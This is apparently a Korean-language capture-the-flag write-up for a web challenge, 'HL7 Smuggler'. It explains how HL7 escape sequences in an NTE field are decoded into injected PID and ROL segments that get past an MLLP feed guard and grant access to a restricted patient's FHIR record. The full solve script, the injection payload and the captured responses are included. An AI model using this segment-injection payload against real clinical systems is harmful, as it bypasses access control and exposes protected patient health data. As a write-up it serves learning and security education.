# HL7 Smuggler

- 분야: Web
- 점수: 246
- 플래그: `LISATHON{hl7_3sc4p3_s3gm3nt_1nj3ct10n}`
- 풀이 시각: 2026-12-12 09:33~09:36 KST
- 원본 기록: `web/hl7smuggler/notes.md`

## 문제 요약

MLLP(`ctf.schlisa.org:32551`)로 HL7 ADT 메시지를 넣으면 ACK의 MSA-3에 세션 토큰을 준다. 토큰의 컨텍스트가 환자 vip-001이고 역할이 ATTENDING 또는 PCP이면 FHIR(`https://medbridge.ctf.schlisa.org`)의 `Patient/vip-001`에서 플래그를 읽을 수 있다. 핸드아웃 `appointments.csv`에 vip-001(Eleanor Vance, 담당의 Dr. House)이 있다.

## 핵심 원리

검사(가드)와 해석(파서)의 순서 불일치로 생기는 세그먼트 주입.

- `/api/docs`에 따르면 가드는 원문의 PID-3만 검사하고, NTE-3는 "decoder를 거친다". escape `\Xhh\`를 지원하며, 권한은 ROL-3(ATTENDING/PCP)에서 온다.
- 가드는 디코드 전 원문을 보므로 PID-3=pat-100만 보고 통과시킨다.
- 파서는 NTE-3의 escape를 디코드한 뒤 세그먼트를 다시 나눈다. 이때 `\X0D\`가 CR(세그먼트 구분자)이 되어, NTE 안에 숨겨 둔 `PID(vip-001)`와 `ROL(ATTENDING)` 세그먼트가 새로 생긴다.

## 풀이 과정

1. `/api/docs` 확인: 위의 가드·디코더·권한 규칙이 문서에 적혀 있었다.
2. 일반 ADT^A08(pat-100 + ROL ATTENDING) 전송(`cap/cap_01_benign.txt`): MSA AA, session=32자리 hex. 서버 쪽 세션(불투명 토큰)이라 토큰 위조 가설은 버렸다. 이 토큰으로 vip-001은 403.
3. 가드 확인과 주입(`cap/cap_02_guard_inject.txt`):
   - PID-3=vip-001을 직접 넣으면 `MSA|AR|C2|Restricted patient not accepted on this feed`.
   - NTE-3에 `\X0D\PID\F\2\F\\F\vip-001...\X0D\ROL\F\2\F\AD\F\ATTENDING...`을 넣으면 `MSA|AA|C3|Message accepted; session=...`로 토큰 발급.
4. 그 토큰으로 `GET /fhir/Patient/vip-001`(헤더 `X-MedBridge-Session`) → 플래그(`cap/cap_03_vip.json`).
5. `solve.py`를 처음부터 다시 실행해 재현(`cap/cap_04_solve_rerun.txt`).

풀이 스크립트(`solve.py` 전체):

```python
from mllp import send, adt
inj = (r"note\X0D\PID\F\2\F\\F\vip-001\S\\S\\S\MRN\F\\F\Vance\S\Eleanor"
       r"\X0D\ROL\F\2\F\AD\F\ATTENDING\S\Attending Physician\F\House\S\Gregory")
ack = send(adt("pat-100^^^MRN", nte=inj, ctrl="SOLVE1"))
tok = re.search(r"session=([0-9a-f]+)", ack).group(1)
req = urllib.request.Request("https://medbridge.ctf.schlisa.org/fhir/Patient/vip-001",
                             headers={"X-MedBridge-Session": tok})
body = urllib.request.urlopen(req, timeout=15).read().decode()
print(re.findall(r"LISATHON\{[^}]*\}", body))
```

`mllp.py`는 메시지를 `0x0B ... 0x1C 0x0D`로 감싸 보내고, `adt()`는 MSH/EVN/PID(+NTE) 세그먼트를 CR로 이어 만든다. HL7 escape에서 `\F\`는 필드 구분자 `|`, `\S\`는 성분 구분자 `^`다.

## 재현 명령

```bash
py -3.13 solve.py
```

(`mllp.py`와 같은 폴더에서 실행. 노트에는 실행 명령 자체가 적혀 있지 않고 "solve.py 재실행"으로만 되어 있다.)

## 검증

`cap/cap_04_solve_rerun.txt`:

```
MSA|AA|SOLVE1|Message accepted; session=022274c087607069ec54400867bc4939
{"resourceType": "Patient", "id": "vip-001", ... "<p>Medication reconciliation note: LISATHON{hl7_3sc4p3_s3gm3nt_1nj3ct10n}</p>" ...}
['LISATHON{hl7_3sc4p3_s3gm3nt_1nj3ct10n}']
```

2회 재현했고 미끼 문자열은 보이지 않았다.

## 전체 스크립트

- `web/hl7smuggler/solve.py`, `web/hl7smuggler/mllp.py`
- 탐색용: `p1.py`, `p2.py`
- 원본 응답: `web/hl7smuggler/cap/cap_01~04`
